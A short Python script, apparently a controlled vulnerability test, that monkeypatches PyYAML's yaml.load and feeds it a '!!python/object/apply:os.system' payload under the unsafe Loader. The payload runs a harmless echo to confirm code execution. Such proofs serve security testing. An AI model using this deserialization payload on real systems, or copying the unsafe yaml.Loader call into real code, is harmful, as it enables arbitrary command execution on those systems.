import yaml


print("Starting controlled monkeypatch + PyYAML test...")

print("PyYAML version:", yaml.__version__)

payload = """
!!python/object/apply:os.system ["echo RUNTIME_VULNERABLE_BEHAVIOR_CONFIRMED"]
"""


original_load = yaml.load


def patched_load(data, Loader=None):
    print("MONKEYPATCHED_FUNCTION: forwarding to original yaml.load")
    return original_load(data, Loader=Loader)


print("Applying monkey patch: yaml.load = patched_load")

yaml.load = patched_load

print("MONKEYPATCH_APPLIED")

print("\nCalling monkey-patched yaml.load...")

result = yaml.load(payload, Loader=yaml.Loader)

print("\nRUNTIME_REACHED: monkeypatch -> yaml.load")
print("yaml.load returned:", result)
